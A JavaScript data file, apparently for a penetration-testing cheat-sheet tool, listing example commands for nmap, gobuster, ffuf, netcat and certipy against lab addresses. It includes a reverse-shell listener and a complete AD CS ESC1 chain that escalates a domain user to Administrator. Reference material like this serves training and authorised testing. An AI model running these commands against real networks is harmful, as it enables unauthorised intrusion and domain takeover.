// Add or edit tools here. Each key is the command people type (lowercase).
// Fields: desc (short summary), notes (optional text), examples ([command, explanation] pairs).
export default {
  nmap: {
    desc: 'Network scanner: finds open ports and the services behind them.',
    examples: [
      ['nmap -sC -sV 10.10.10.10', 'default scripts and version detection'],
      ['nmap -p- --min-rate 5000 10.10.10.10', 'scan all 65535 ports quickly'],
      ['nmap -sC -sV -oN scan.txt -p 22,80 10.10.10.10', 'scan chosen ports and save the output'],
    ],
  },
  gobuster: {
    desc: 'Brute-forces web directories, files and subdomains from a wordlist.',
    examples: [
      ['gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt', 'find hidden directories'],
      ['gobuster dir -u http://target -w common.txt -x php,txt', 'also try these file extensions'],
    ],
  },
  ffuf: {
    desc: 'Fast web fuzzer. FUZZ in the URL or a header marks where each wordlist entry goes.',
    notes: 'Use -fs <size> to hide responses of a given size when everything looks the same.',
    examples: [
      ['ffuf -u http://target/FUZZ -w common.txt', 'discover directories and files'],
      ['ffuf -u http://target -H "Host: FUZZ.target.htb" -w subdomains.txt -fs 1234', 'find virtual hosts'],
    ],
  },
  nc: {
    desc: 'Netcat: reads and writes data over network connections.',
    examples: [
      ['nc -lvnp 4444', 'listen for an incoming connection, such as a reverse shell'],
      ['nc 10.10.10.10 80', 'connect to a port by hand'],
      ['nc -zv 10.10.10.10 1-1000', 'quick check of which ports are open'],
    ],
  },
  certipy: {
    desc: 'A powerful toolkit for enumerating and abusing Active Directory Certificate Services (AD CS)',
    notes: 'Sub commands include find, req, auth, relay, shadow, forge, ca, template, account.',
    examples: [
      ['certipy find -u domain.user@lab.local -p superSecureP@ssword -dc-ip 10.10.10.1 -vulnerable -stdout', 'Find vulnerable templates'],
      ['certipy req -u domain.user@lab.local -p superSecureP@ssword -dc-ip 10.10.10.1 -target-ip 10.10.10.5 -ca lab-LAB-DC-CA -template ESC1 -upn Administrator', 'Request a certificate with alternate UPN using vulnerable certificate'],
      ['certipy auth -pfx administrator.pfx -username administrator -domain lab.local -dc-ip 10.10.10.1', 'Authenticate to the domain as administrator using the new certificate'],
    ],
  },
};